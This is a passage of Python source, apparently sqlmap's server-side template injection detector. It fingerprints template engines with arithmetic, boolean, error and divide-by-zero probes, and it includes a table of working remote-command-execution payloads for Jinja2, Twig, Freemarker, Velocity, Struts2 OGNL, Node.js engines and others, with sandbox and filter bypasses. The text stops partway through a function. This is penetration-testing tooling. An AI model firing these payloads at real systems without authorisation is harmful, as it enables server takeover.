#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import difflib
import re
import time

from collections import namedtuple

from lib.core.common import beep
from lib.core.common import randomInt
from lib.core.common import randomStr
from lib.core.common import urldecode
from lib.core.convert import getUnicode
from lib.core.convert import htmlUnescape
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.enums import CUSTOM_LOGGING
from lib.core.enums import HTTP_HEADER
from lib.core.enums import PLACE
from lib.core.settings import SSTI_ERROR_SIGNATURES
from lib.core.settings import UPPER_RATIO_BOUND
from lib.request.connect import Connect as Request
from lib.utils.nonsql import blockedStatus
from lib.utils.nonsql import customPostOriginalValue
from lib.utils.nonsql import customPostPayload
from lib.utils.nonsql import quote as _quote
from lib.utils.nonsql import ratio as _ratio
from lib.utils.nonsql import reportFinding
from lib.utils.nonsql import reportText
from lib.utils.nonsql import skipParameter
from lib.utils.nonsql import storeAbility


SSTI_PLACES = (PLACE.GET, PLACE.POST, PLACE.COOKIE, PLACE.CUSTOM_POST)

# Each Engine entry defines detection payloads and expected behaviour for one
# template engine.  Arithmetic fields use %d placeholders filled with randomInt()
# at probe time so a static "49" on the page cannot produce a false positive.
# Engines are listed in detection-priority order.
Engine = namedtuple("Engine", (
    "name",             # human-readable engine name
    "family",           # language family (python, php, java, ruby, nodejs)
    "delimiter",        # expression delimiter opening (e.g. "{{")
    "delimiterClose",   # expression delimiter closing (e.g. "}}")
    "errorRegex",       # combined engine-specific error regex (None for "no specific signature")
    "errorProbes",      # tuple of malformed payload suffixes that trigger engine errors
    "arithmeticFmt",    # arithmetic proof with two %d placeholders (e.g. "{{ %d*%d }}"), or ""
    "arithmeticUnescapedFmt",  # same with escape bypass (e.g. "{{ (%d*%d)|safe }}"), or ""
    "booleanTrue",      # boolean true payload
    "booleanFalse",     # boolean false payload
    "trueRendered",     # what true renders as (for response matching)
    "falseRendered",    # what false renders as
    "distinguishingProbe",  # cross-engine disambiguation probe (None if n/a)
    "distinguishingResult", # expected substring from disambiguation probe
    "expressionFmt",        # format string for wrapping expressions (e.g. "{{ %s }}"), or ""
    "rcePayloads",          # tuple of (payload_template, description) with {CMD} for command, or ()
))


def _arithmeticPayload(fmt, a, b):
    # Substitute the two operands into the first two %d tokens by literal replacement rather than
    # %-formatting: some engines' delimiters contain a literal '%' (e.g. ERB '<%= ... %>'), where
    # fmt % (a, b) raises ValueError and would silently disable arithmetic detection for them.
    return fmt.replace("%d", str(a), 1).replace("%d", str(b), 1)


def _degroup(text):
    # Strip digit-group (thousands) separators so an arithmetic result still matches when the
    # engine formats large numbers with grouping (e.g. FreeMarker renders 234*567 as "132,678").
    # Only separators sitting between digits are removed, so ordinary text is untouched.
    return re.sub(u"(?<=\\d)[,\u00a0\u202f\u2009']" + u"(?=\\d)", "", getUnicode(text))


def _nodeRce(fmt):
    # Note: ES modules don't have the 'mainModule', while the older versions of Node.js don't have the 'getBuiltinModule'
    return (((fmt % "process.mainModule.require('child_process').execSync('{CMD}')"), "mainModule + execSync"),
            ((fmt % "process.getBuiltinModule('child_process').execSync('{CMD}')"), "getBuiltinModule + execSync"))


_ENGINE_TABLE = (
    # -- Python -------------------------------------------------------------------------------------------
    Engine("Jinja2", "python",
           "{{", "}}",
           r"(?i)(?:jinja2\.exceptions\.\w+|TemplateSyntaxError|UndefinedError|TemplateNotFound|TemplateAssertionError)",
           ("{{", "{{ }}", "{{ unknown|filter }}"),
           "{{ %d*%d }}", "{{ (%d*%d)|safe }}",
           "{{ True }}", "{{ False }}", "True", "False",
           # Note: Tornado renders "True"/"False" too, but it has no filters, while in Nunjucks (and JavaScript) that is still "98765"
           "{{ 98765|float }}", "98765.0",
           "{{ %s }}",
           # Jinja2: try multiple RCE paths in order (cycler -> config -> lipsum -> attr()-chain).
           # The last one is dot-/underscore-free (filters + \x5f-escaped dunders), bypassing
           # sanitisers that block '.'/'_' (the CVE-2025-23211 Tandoor technique).
           (("{{ cycler.__init__.__globals__.os.popen('{CMD}').read() }}", "cycler.__globals__"),
            ("{{ config.from_envvar.__globals__.__builtins__.__import__('os').popen('{CMD}').read() }}", "config.from_envvar chain"),
            ("{{ lipsum.__globals__.os.popen('{CMD}').read() }}", "lipsum.__globals__"),
            ("{{ cycler|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('{CMD}')|attr('read')() }}", "attr() filter chain (dot/underscore-free)"))),
    Engine("Tornado", "python",
           "{{", "}}",
           r"(?i)(?:tornado\.template|tornado[/\\]template\.py)",
           ("{{", "{{ }}", "{% unknown %}"),
           "{{ %d*%d }}", "{% raw %d*%d %}",
           "{{ True }}", "{{ False }}", "True", "False",
           "{{ datetime.date.min }}", "0001-01-01",     # Note: module 'datetime' is a part of the namespace
           "{{ %s }}",
           (("{{ __import__('os').popen('{CMD}').read() }}", "__import__('os').popen"),)),
    Engine("Mako", "python",
           "${", "}",
           r"(?i)(?:mako\.exceptions\.\w+|mako\.runtime|CompileException|SyntaxException)",
           ("${", "${}", "<%", "<%!"),
           "${%d*%d}", "",
           "${True}", "${False}", "True", "False",
           None, None,  # capital True/False uniquely identifies Mako within the ${ } family (Freemarker/Spring render lowercase true/false)
           "${%s}",
           # Mako: popen captures output; self.module.runtime path needs no <%import%> preamble
           (("${self.module.runtime.util.os.popen('{CMD}').read()}", "self.module.runtime.util.os.popen"),
            ("<%import os%>${os.popen('{CMD}').read()}", "import os + popen"))),
    # -- PHP ----------------------------------------------------------------------------------------------
    Engine("Twig", "php",
           "{{", "}}",
           r"(?i)(?:Twig[\\_]Error|Twig[\\_]Environment|syntax error, unexpected|Unknown (?:filter|function|test|tag))",
           ("{{", "{{ }}", "{{ unknown|filter }}"),
           "{{ %d*%d }}", "{{ (%d*%d)|raw }}",
           "{{ true }}", "{{ false }}", "1", "",
           # '_self' renders 'Twig_Template' (Twig 1) or '__string_template__...' (Twig 2/3);
           # 'emplate' is the substring common to both, so the probe is version-stable
           "{{ _self }}", "emplate",
           "{{ %s }}",
           # Twig: filter() chain first; then sort()/map() callbacks, which double as classic
           # sandbox escapes when 'filter' is not on the policy allow-list (DEEP1 Phishtale)
           (("{{ ['{CMD}']|filter('system') }}", "filter('system')"),
            ("{{ ['{CMD}']|filter('exec') }}", "filter('exec')"),
            ("{{ ['{CMD}']|filter('shell_exec') }}", "filter('shell_exec')"),
            ("{{ ['{CMD}', '']|sort('system')|join }}", "sort('system') sandbox escape"),
            ("{{ ['{CMD}']|map('system')|join }}", "map('system') sandbox escape"))),
    Engine("Smarty", "php",
           "{", "}",
           r"(?i)(?:Smarty\\?\w*Exception|Syntax error in template)",
           ("{", "{if}", "{$x|}"),
           "{%d*%d}", "{(%d*%d) nofilter}",
           "{true}", "{false}", "1", "",
           "{'sstimark'|upper}", "SSTIMARK",
           "{%s}",
           # Note: Smarty 5 refuses the PHP functions
           (("{system('{CMD}')}", "system()"),)),
    # -- Java ---------------------------------------------------------------------------------------------
    Engine("Freemarker", "java",
           "${", "}",
           r"(?i)(?:freemarker\.(?:core|template|extract|cache)\.\w+|ParseException|InvalidReferenceException|TemplateException)",
           ("${", "${}", "<#if ", "<#--"),
           "${%d*%d}", "${(%d*%d)?no_esc}",
           # modern FreeMarker errors on a bare ${true} ("boolean_format"); ?c gives the
           # computer-format "true"/"false" string, so the boolean oracle works on real FreeMarker
           "${true?c}", "${false?c}", "true", "false",
           # Freemarker '?builtin' syntax (SpEL/Thymeleaf can't parse '?upper_case' -> errors there),
           # giving an intrinsic, non-empty discriminator from Spring within the shared '${ }' family
           '${"sstimark"?upper_case}', "SSTIMARK",
           "${%s}",
           # Freemarker: classic -> indirect-assign fallback
           (("${'freemarker.template.utility.Execute'?new()('{CMD}')}", "Execute?new"),
            ("<#assign ex='freemarker.template.utility.Execute'?new()>${ex('{CMD}')}", "assign+new"))),
    Engine("Velocity", "java",
           "$", "",
           r"(?i)(?:org\.apache\.velocity\.(?:runtime|exception)\.\w+|ParseErrorException|MethodInvocationException|ResourceNotFoundException)",
           ("$", "#if(", "#set($x=)"),
           "", "",
           "#if(true) TRUE #end", "#if(false) TRUE #else FALSE #end", "TRUE", "FALSE",
           "#* velocity *#", "",
           "",  # no generic expression wrapper
           # Velocity (pre-2.3; patched by CVE-2020-13936). Primary: portable String.class.forName()
           # reflection chain - needs NO velocity-tools $class in the context - reading the process
           # stdout byte-by-byte so the command output is rendered in-band. Fallback: the velocity-tools
           # ClassTool ($class) form, for apps that expose it.
           (("#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))"
             "#set($chr=$x.class.forName('java.lang.Character'))"
             "#set($str=$x.class.forName('java.lang.String'))"
             "#set($ex=$rt.getRuntime().exec('{CMD}'))#set($w=$ex.waitFor())"
             "#set($out=$ex.getInputStream())"
             "#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end", "String.class.forName chain"),
            ("#set($str=$class.inspect('java.lang.String').type)"
             "#set($chr=$class.inspect('java.lang.Character').type)"
             "#set($ex=$class.inspect('java.lang.Runtime').type.getRuntime().exec('{CMD}'))#set($w=$ex.waitFor())"
             "#set($out=$ex.getInputStream())"
             "#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end", "ClassTool chain"))),
    Engine("Spring EL / Thymeleaf", "java",
           "${", "}",
           r"(?i)(?:org\.springframework\.expression\.\w+|org\.thymeleaf\.\w+|SpelEvaluationException|TemplateProcessingException|ExpressionParsingException|ValidationFailedException)",
           ("${", "${}", "#{", "*{"),
           "${%d*%d}", "",
           "${true}", "${false}", "true", "false",
           # SpEL Java method call (Freemarker uses '?upper_case', not '.toUpperCase()' -> errors
           # there), giving an intrinsic, non-empty discriminator from Freemarker in '${ }' (Note: there is no replaceFirst()
           # in JavaScript, where Lodash uses the same delimiters)
           "${'sstimark'.toUpperCase().replaceFirst('SS','TT')}", "TTTIMARK",
           "${%s}",
           # SpEL: read the process stdout (so output is captured, not just a Process object);
           # then a blind exec; then the OGNL form for engines that parse OGNL instead of SpEL
           (("${new java.io.BufferedReader(new java.io.InputStreamReader(T(java.lang.Runtime).getRuntime().exec('{CMD}').getInputStream())).readLine()}", "SpEL readLine (output)"),
            ("${T(java.lang.Runtime).getRuntime().exec('{CMD}')}", "T(Runtime).exec (blind)"),
            ("${(#rt=@java.lang.Runtime@getRuntime()).exec('{CMD}')}", "OGNL @Runtime@getRuntime (blind)"))),
    Engine("Struts2 (OGNL)", "java",
           "%{", "}",
           r"(?i)(?:ognl\.(?:OgnlException|NoSuchPropertyException|MethodFailedException|InappropriateExpressionException|ExpressionSyntaxException)|com\.opensymphony\.xwork2|There is no Action mapped for|Struts (?:Problem Report|has detected an unhandled exception)|InaccessibleObjectException)",
           ("%{", "%{}", "%{1/0}"),
           "%{%d*%d}", "",
           "%{true}", "%{false}", "true", "false",
           None, None,  # '%{' is unique in the table -> arithmetic proof alone names Struts2 OGNL
           "%{%s}",
           # Struts2 OGNL: modern chain resets the sandbox (#_memberAccess) then reads the process
           # stdout in-band; the legacy @Runtime@ form is a blind fallback for old (pre-sandbox) Struts.
           (("%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#p=new java.lang.ProcessBuilder(new java.lang.String[]{'/bin/sh','-c','{CMD}'})).(#p.redirectErrorStream(true)).(#pr=#p.start()).(#sc=new java.util.Scanner(#pr.getInputStream()).useDelimiter('\\\\A')).(#sc.hasNext()?#sc.next():'')}", "memberAccess reset + ProcessBuilder (output)"),
            ("%{(#a=@java.lang.Runtime@getRuntime().exec('{CMD}'))}", "@Runtime@getRuntime (blind, legacy)"))),
    # -- Ruby ---------------------------------------------------------------------------------------------
    Engine("ERB", "ruby",
           "<%=", "%>",
           r"(?i)(?:erb|SyntaxError|undefined local variable|no implicit conversion|wrong number of arguments|\(erb\):\d+)",
           ("<%=", "<%", "<%#", "<%= foo.unknown_method %>"),
           "<%= %d*%d %>", "<%= raw %d*%d %>",
           "<%= true %>", "<%= false %>", "true", "false",
           "<%= 'sstimark'.upcase %>", "SSTIMARK",
           "<%= %s %>",
           # ERB: backtick captures output; system() returns only exit status
           (("<%= `{CMD}` %>", "backtick"),)),
    # -- Node.js ------------------------------------------------------------------------------------------
    Engine("EJS", "nodejs",
           "<%=", "%>",
           r"(?i)(?:\bejs:\d+|node_modules/ejs/|Could not find matching close tag for)",
           ("<%=", "<%"),
           "<%= %d*%d %>", "<%- %d*%d %>",
           "<%= true %>", "<%= false %>", "true", "false",
           "<%= 'ssti' + typeof __append %>", "sstifunction",     # Note: internal variable of the compiled template
           "<%= %s %>",
           _nodeRce("<%%= %s %%>")),
    Engine("Eta", "nodejs",
           "<%=", "%>",
           r"(?:node_modules/eta/|EtaParseError|EtaRuntimeError|Bad template syntax)",
           ("<%=", "<%"),
           "<%= %d*%d %>", "<%- %d*%d %>",
           "<%= true %>", "<%= false %>", "true", "false",
           "<%= 'ssti' + typeof __eta %>", "sstiobject",     # Note: internal variable of the compiled template
           "<%= %s %>",
           _nodeRce("<%%= %s %%>")),
    Engine("Lodash/Underscore", "nodejs",
           "<%=", "%>",
           r"(?i)node_modules/(?:lodash|underscore)",
           ("<%=", "<%"),
           "<%= %d*%d %>", "<%- %d*%d %>",
           "<%= true %>", "<%= false %>", "true", "false",
           "<%= 'ssti' + typeof __p %>", "sstistring",     # Note: internal variable of the compiled template
           "<%= %s %>",
           _nodeRce("<%%= %s %%>")),
    Engine("doT", "nodejs",
           "{{=", "}}",
           r"(?i)node_modules/dot/",
           ("{{=", "{{= }}"),
           "{{= %d*%d }}", "",
           "{{= true }}", "{{= false }}", "true", "false",
           None, None,  # '{{=' is unique in the table
           "{{= %s }}",
           _nodeRce("{{= %s }}")),
    Engine("Nunjucks", "nodejs",
           "{{", "}}",
           r"(?i)(?:nunjucks|Template render error)",
           ("{{", "{{ }}", "{{ unknown() }}"),
           "{{ %d*%d }}", "{{ (%d*%d)|safe }}",
           "{{ true }}", "{{ false }}", "true", "false",
           "{{ 'sstimark'.toUpperCase() }}", "SSTIMARK",
           "{{ %s }}",
           (("{{ range.constructor('c',\"return process.mainModule.require('child_process').execSync(c)+''\")('{CMD}') }}", "range.constructor + mainModule"),
            ("{{ range.constructor('c',\"return process.getBuiltinModule('child_process').execSync(c)+''\")('{CMD}') }}", "range.constructor + getBuiltinModule"))),
    Engine("Pug/Jade", "nodejs",
           "#{", "}",
           r"(?i)(?:pug|jade|Cannot read propert|is not a function|TypeError|ReferenceError)",
           ("#{", "!{", "#{ }"),
           "#{%d*%d}", "!{%d*%d}",
           "#{true}", "#{false}", "true", "false",
           None, None,
           "#{%s}",
           (("#{global.process.mainModule.require('child_process').execSync('{CMD}')}", "execSync"),)),
    Engine("Handlebars", "nodejs",
           "{{", "}}",
           r"(?i)(?:handlebars|Handlebars|Parse error on line|\{\{[\w.]+\}\})",
           ("{{", "{{#if}}", "{{/each}}"),
           "", "",
           "{{#if true}}yes{{/if}}", "{{#if false}}yes{{/if}}", "yes", "",
           None, None,
           "",  # no generic expression wrapper without registered helpers
           ()),  # RCE requires pre-registered helpers; not generically exploitable
)




# What closes the existing expression (e.g. '"}}' for {{ "Hello " + "VALUE" }}), by (place, parameter)
_breakouts = {}


def _delim(place):
    return (conf.cookieDel or ';') if place == PLACE.COOKIE else (conf.paramDel or '&')


def _confParameters(place):
    try:
        return conf.parameters.get(place, "")
    except AttributeError:
        return conf.parameters[place] if place in conf.parameters else ""


def _originalValue(place, parameter):
    """Original value of the parameter, along with what closes the expression that the value is a part of (if any)"""

    return (_plainValue(place, parameter) or "") + _breakouts.get((place, parameter), "")


def _plainValue(place, parameter):
    if place == PLACE.CUSTOM_POST:
        return customPostOriginalValue(place, parameter)
    for segment in _confParameters(place).split(_delim(place)):
        name, _, value = segment.partition('=')
        if name.strip() == parameter:
            return urldecode(value, convall=True, spaceplus=place != PLACE.COOKIE)     # Note: encoded (back) in _send()
    return conf.paramDict.get(place, {}).get(parameter) or ""


def _replaceSegment(place, parameter, value):
    delimiter = _delim(place)
    raw = _confParameters(place)
    retVal, replaced = [], False

    for part in raw.split(delimiter):
        name, _, _ = part.partition('=')
        if not replaced and name.strip() == parameter:
            retVal.append("%s=%s" % (name, value))
            replaced = True
        else:
            retVal.append(part)

    if not replaced:
        retVal = []
        for name, oldValue in conf.paramDict.get(place, {}).items():
            retVal.append("%s=%s" % (name, value if name == parameter else oldValue))

    return delimiter.join(retVal)


def _send(place, parameter, value, errorBody=False):
    """Issue a single HTTP request with the target parameter set to `value`.
    Temporarily mutates conf.parameters so sqlmap's normal request machinery
    (URL construction, cookies, headers, encodings) is fully preserved."""

    old_params = conf.parameters.get(place, "")
    kwargs = {"raise404": False, "silent": True}
    if place == PLACE.CUSTOM_POST:
        payload = customPostPayload(place, parameter, value)
        if payload is None:
            return None
        kwargs["post"] = payload
    else:
        # URL-encode the injected value so payload metacharacters survive on the wire: '%' (OGNL/ERB
        # delimiters, e.g. Struts2 '%{...}'), '#' (OGNL context vars / fragment delimiter), and '&'/'='/
        # space would otherwise be mangled or split by the server before the template ever sees them.
        conf.parameters[place] = _replaceSegment(place, parameter, _quote(value, safe=""))
        if place == PLACE.COOKIE:
            kwargs["cookie"] = conf.parameters[place]

    try:
        if conf.verbose >= 3:
            logger.log(CUSTOM_LOGGING.PAYLOAD, "%s=%s" % (parameter, value))
        page, _, code = Request.getPage(**kwargs)
        # a transport failure or a BLOCKED/ERROR status (5xx, 403/429) is not a usable oracle sample -
        # signal None so the detection routines (which reject None) can never decide on it. Error
        # probes opt into keeping a 5xx body because template exceptions commonly arrive with HTTP 500.
        if blockedStatus(code) and not (errorBody and code >= 500):
            return None
        return page or ""
    except Exception as ex:
        logger.debug("SSTI probe request failed: %s" % getUnicode(ex))
        return None
    finally:
        if place != PLACE.CUSTOM_POST:
            conf.parameters[place] = old_params


def _isError(page, engine):
    if not engine.errorRegex:
        return False
    return bool(re.search(engine.errorRegex, getUnicode(page or "")))


def _backendFromError(page):
    page = getUnicode(page or "")
    for name, regex in SSTI_ERROR_SIGNATURES:
        if re.search(regex, page):
            return name
    return None


def _boolean(truthy, falsy):
    """Return the reproducible true page when true/false probes diverge.
    Both true AND false pages must be independently reproducible."""

    truePage = truthy()
    if truePage is None:
        return None

    truePage2 = truthy()
    if truePage2 is None or _ratio(truePage, truePage2) < UPPER_RATIO_BOUND:
        return None

    falsePage = falsy()
    if falsePage is None:
        return None

    falsePage2 = falsy()
    if falsePage2 is None or _ratio(falsePage, falsePage2) < UPPER_RATIO_BOUND:
        return None

    if _ratio(truePage, falsePage) < UPPER_RATIO_BOUND:
        return truePage

    return None


def _probeArithmetic(place, parameter, engine):
    """Inject a random arithmetic expression and its control pair (different
    operands, different result).  Both results must appear for their respective
    payloads and NOT bleed across, proving the template is executing the expression
    rather than a static '49' appearing on the page by coincidence."""

    if not engine.arithmeticFmt:
        return False

    original = _originalValue(place, parameter) or ""
    a, b = randomInt(3), randomInt(3)
    c = b + 1  # different operand -> different result

    result1 = str(a * b)
    result2 = str(a * c)

    for fmt in (engine.arithmeticFmt, engine.arithmeticUnescapedFmt):
        if not fmt:
            continue

        try:
            p1 = original + _arithmeticPayload(fmt, a, b)
            p2 = original + _arithmeticPayload(fmt, a, c)
        except (ValueError, TypeError):
            logger.debug("SSTI arithmetic: format failed for engine '%s' with fmt=%r" % (engine.name, fmt))
            continue

        page1 = _send(place, parameter, p1)
        page2 = _send(place, parameter, p2)

        if not page1 or not page2:
            continue

        text1 = getUnicode(page1)
        text2 = getUnicode(page2)

        # Match against a digit-group-stripped copy so a grouped result (e.g. FreeMarker's
        # "132,678") still counts. Note: reflected payload carries only the operands, hence a page
        # that both repeats the value (e.g. inside of a search box) and evaluates it counts too
        norm1, norm2 = _degroup(text1), _degroup(text2)

        # Each result must appear in its own response and NOT in the other
        if result1 in norm1 and result2 not in norm1 and result2 in norm2 and result1 not in norm2:
            # Note: same expression without the template syntax must not be evaluated (e.g. page being a calculator)
            control = _send(place, parameter, original + " %d*%d" % (a, b))
            return control is not None and result1 not in _degroup(control)

    return False


def _probeError(place, parameter, engine):
    """Inject each error probe suffix and check for engine-specific error messages."""
    if not engine.errorRegex or not engine.errorProbes:
        return None

    original = _originalValue(place, parameter) or ""

    for probe in engine.errorProbes:
        payload = original + probe
        page = _send(place, parameter, payload, errorBody=True)
        if not page:
            continue
        # Note: page mentioning the engine in its regular content (e.g. documentation) or reflecting the words from the probe is not an error
        if _isError(page, engine) and not _isError(_send(place, parameter, original + re.sub(r"\W+", " ", probe), errorBody=True), engine):
            return page
    return None


# A divide-by-zero error is language-family specific, which separates engines that SHARE a
# delimiter but run on different runtimes (Jinja2/Python vs Twig/PHP in '{{ }}', or Mako/Python
# vs Freemarker/Spring/Java in '${ }'). Matching is case-SENSITIVE so Python's lowercase
# 'division by zero' is not confused with PHP's capitalised 'Division by zero'. JS is omitted on
# purpose: 1/0 yields Infinity there rather than an error, so it carries no family signal.
_FAMILY_DIVZERO = (
    ("python", re.compile(r"division by zero")),
    ("ruby",   re.compile(r"divided by 0")),
    ("php",    re.compile(r"DivisionByZeroError|Division by zero")),
    ("java",   re.compile(r"ArithmeticException|/ by zero")),
)


def _probeFamily(place, parameter, engine, cache):
    """Inject a divide-by-zero inside the engine's delimiter and infer the backend language
    family from the resulting error. Returns the family string or None. Responses are cached by
    payload so engines that share a delimiter ('{{1/0}}' etc.) cost a single request."""

    if not engine.arithmeticFmt or not engine.delimiterClose:
        return None

    payload = (_originalValue(place, parameter) or "") + engine.delimiter + "1/0" + engine.delimiterClose
    if payload not in cache:
        cache[payload] = _send(place, parameter, payload, errorBody=True)
    page = cache[payload]
    if not page:
        return None

    text = getUnicode(page)
    if any(regex.search(getUnicode(_send(place, parameter, _originalValue(place, parameter) or "", errorBody=True) or "")) for _, regex in _FAMILY_DIVZERO if regex.search(text)):
        return None                          # part of the regular content
    if payload in text:                      # raw reflection -> template did not execute it
        return None
    for family, regex in _FAMILY_DIVZERO:
        if regex.search(text):
            return family
    return None


def _probeDistinguishing(place, parameter, engine):
    """Send the engine-specific fingerprint probe and verify the response.
    For probes with a non-empty expected result, the result must appear and the
    raw probe must NOT be reflected verbatim.
    For empty-result (comment-style) probes, the response must stay similar to
    baseline and the probe must NOT appear in the output."""

    if not engine.distinguishingProbe:
        return False

    original = _originalValue(place, parameter) or ""
    probe = engine.distinguishingProbe
    page = _send(place, parameter, original + probe)
    if page is None:
        return False

    text = getUnicode(page)

    # Reject raw reflection: if the probe appears verbatim, the template didn't execute it
    if probe in text:
        return False

    # Note: same text without the template syntax - it must neither have the expected result (e.g. page that turns everything
    # into uppercase), nor be the same as the original one (e.g. parameter not being used at all)
    control = _send(place, parameter, original + re.sub(r"\W+", "", probe))
    if control is None:
        return False

    if engine.distinguishingResult:
        return engine.distinguishingResult in text and engine.distinguishingResult not in getUnicode(control)

    # Empty-result (comment-style) probe: response must stay similar to baseline (Note: repeated for different
    # values as a page changing on its own, or being only slightly dependent on the value, passes it by chance)
    for suffix in ("", randomStr(4, lowercase=True), randomStr(8, lowercase=True)):
        baseline = _send(place, parameter, original + suffix)
        page = _send(place, parameter, original + suffix + probe)
        control = _send(place, parameter, original + suffix + re.sub(r"\W+", "", probe))
        if None in (baseline, page, control) or _ratio(page, baseline) < UPPER_RATIO_BOUND or _ratio(control, baseline) >= UPPER_RATIO_BOUND:
            return False
    return True


def _detectBoolean(place, parameter, engine):
    """Establish a boolean oracle for this engine. Returns the true template or None."""
    original = _originalValue(place, parameter) or ""

    # arithmetic-only engines (e.g. Struts2 OGNL) carry no boolean payloads - nothing to do here
    if not engine.booleanTrue or not engine.booleanFalse:
        return None

    truePayload = original + engine.booleanTrue
    falsePayload = original + engine.booleanFalse

    truePage = _send(place, parameter, truePayload)
    falsePage = _send(place, parameter, falsePayload)
    if truePage is None or falsePage is None:
        return None

    trueText, falseText = getUnicode(truePage), getUnicode(falsePage)

    # a raw payload surviving in the response means the template did NOT evaluate it
    if truePayload in trueText or falsePayload in falseText:
        return None

    # an engine ERROR page is not a valid boolean rendering: a syntactically invalid true/false pair
    # that merely trips two DIFFERENT error messages would otherwise diverge and fake an oracle
    if _isError(truePage, engine) or _isError(falsePage, engine):
        return None

    if engine.trueRendered:
        # attribution guard: the true marker must be ABSENT from the untouched baseline (else it is
        # page furniture, not our evaluated output), PRESENT in the true page, and ABSENT from the
        # false page - so the divergence is provably OUR rendered boolean, not incidental page drift
        baseline = getUnicode(_send(place, parameter, original) or "")
        if engine.trueRendered in baseline:
            return None
        if engine.trueRendered not in trueText or engine.trueRendered in falseText:
            return None

        # Note: 'true' and 'false' could be just remains of the reflected payload (e.g. page that strips special characters),
        # hence the same has to be rendered for a comparison, where such words are not used
        if engine.trueRendered.lower() in engine.booleanTrue.lower():
            a, b = randomInt(3), randomInt(3)
            conditions = (str(a), "0") if engine.name == "Handlebars" else ("(%d==%d)" % (a, a), "(%d==%d)" % (a + b, a))     # Note: Handlebars doesn't have operators
            for condition, expected in zip(conditions, (True, False)):
                payload = re.sub(r"\b(?:%s)\b" % ("[Tt]rue" if expected else "[Ff]alse"), condition, engine.booleanTrue if expected else engine.booleanFalse)
                page = _send(place, parameter, original + payload)
                if page is None or (engine.trueRendered in getUnicode(page)) != expected:
                    return None

    return _boolean(lambda p=truePayload: _send(place, parameter, p),
                    lambda p=falsePayload: _send(place, parameter, p))


def _booleanUniquelyIdentifies(engine):
    """Returns True when the engine's boolean rendering signature is unique
    among all engines sharing the same delimiter, allowing exact naming."""
    siblings = [e for e in _ENGINE_TABLE if e.delimiter == engine.delimiter]
    signature = (engine.booleanTrue, engine.booleanFalse,
                 engine.trueRendered, engine.falseRendered)
    count = sum((e.booleanTrue, e.booleanFalse,
                 e.trueRendered, e.falseRendered) == signature for e in siblings)
    return count == 1


def _familyUniquelyIdentifies(engine):
    """Returns True when the engine's language family is unique among engines sharing the
    same delimiter, so a divide-by-zero family probe is enough to name it exactly."""
    siblings = [e for e in _ENGINE_TABLE if e.delimiter == engine.delimiter]
    return sum(e.family == engine.family for e in siblings) == 1


# Delimiters shared by more than one engine in _ENGINE_TABLE; a match on any of these
# needs the full cross-engine comparison to disambiguate (Jinja2/Twig/Handlebars for
# "{{", Freemarker/SpringEL/Mako for "${"). Any other delimiter is unique to one engine.
_SHARED_DELIMITERS = frozenset(("{{", "${", "<%="))


def _fingerprint(place, parameter):
    """Identify the template engine and confirm injection. Returns (engine, evidence)
    where evidence is a dict of detection results, or (None, None).

    Scoring: arithmetic(3) + boolean(2) + error(1) + distinguishing(2) + family(1).
    Engines sharing delimiters require error, distinguishing, unique boolean rendering, or a
    uniquely-identifying language family to be named exactly; otherwise they are reported as
    family/probable."""

    bestEngine = None
    bestEvidence = None
    bestScore = 0
    divZeroCache = {}

    for engine in _ENGINE_TABLE:
        evidence = {}
        score = 0

        # Phase 1: Arithmetic in-band proof with control pair (strongest)
        if _probeArithmetic(place, parameter, engine):
            evidence["arithmetic"] = True
            score += 3

        # Phase 2: Boolean oracle
        if _detectBoolean(place, parameter, engine) is not None:
            evidence["boolean"] = True
            score += 2

        # Phase 3: Error-based fingerprinting
        errorPage = _probeError(place, parameter, engine)
        if errorPage is not None:
            if _isError(errorPage, engine):
                evidence["error"] = True
                score += 1

        # Phase 4: Distinguishing probe (breaks ties within delimiter families)
        if _probeDistinguishing(place, parameter, engine):
            evidence["distinguishing"] = True
            score += 2

        # Phase 5: language-family confirmation via divide-by-zero error class
        if _probeFamily(place, parameter, engine, divZeroCache) == engine.family:
            evidence["family"] = True
            score += 1

        if score > bestScore:
            bestScore = score
            bestEngine = engine
            bestEvidence = evidence

        # A decisive arithmetic proof on an engine whose delimiter no other engine shares
        # is unambiguous: stop scanning the remaining engines (all phases of THIS engine
        # already ran, so its evidence is complete) instead of exhaustively testing all nine.
        if bestEngine is engine and evidence.get("arithmetic") and engine.delimiter not in _SHARED_DELIMITERS:
            break

    # CONFIRMED requires an EVALUATION proof - in-band arithmetic (randomized pair) or a template
    # boolean oracle. Weak signals (error / distinguishing / family) are NOT summed into a
    # confirmation: the old `score >= 3` let boolean+error, distinguishing+error, or even a lone
    # generic parser error "confirm" SSTI with no proof the template actually evaluated our input
    # (and then drive automatic RCE on an unproven finding).
    if bestEngine and (bestEvidence.get("arithmetic") or bestEvidence.get("boolean")):
        # For engines with ambiguous delimiters (shared by multiple engines),
        # name a specific engine when: error fingerprint, distinguishing probe,
        # or boolean rendering is unique within the delimiter family.
        _FAMILY = {
            "{{": "Jinja2/Twig/Handlebars-like",
            "${": "Freemarker/SpringEL/Mako-like",
            "<%=": "ERB/EJS-like",
        }
        if bestEngine.delimiter in _FAMILY:
            if (bestEvidence.get("error") or
                bestEvidence.get("distinguishing") or
                (bestEvidence.get("boolean") and _booleanUniquelyIdentifies(bestEngine)) or
                (bestEvidence.get("family") and _familyUniquelyIdentifies(bestEngine))):
                pass  # specific engine name stands
            else:
                bestEngine = bestEngine._replace(
                    name="%s (probable %s)" % (_FAMILY[bestEngine.delimiter], bestEngine.name))
        return bestEngine, bestEvidence

    # weak signals only (parser reachable, but NO evaluation proof) -> informational, NOT confirmed
    if bestEngine and bestScore >= 1:
        logger.info("%s parameter '%s' reaches a template parser (evidence: %s) but SSTI could not "
                    "be confirmed (no expression evaluation)" % (place, parameter, ", ".join(sorted(bestEvidence)) or "error"))
        return None, None

    # generic parser-family error only -> informational, never a confirmed engine
    for suffix in ("{{", "${", "<%=", "#{"):
        page = _send(place, parameter, _originalValue(place, parameter) + suffix, errorBody=True)
        backend = _backendFromError(page) if page else None
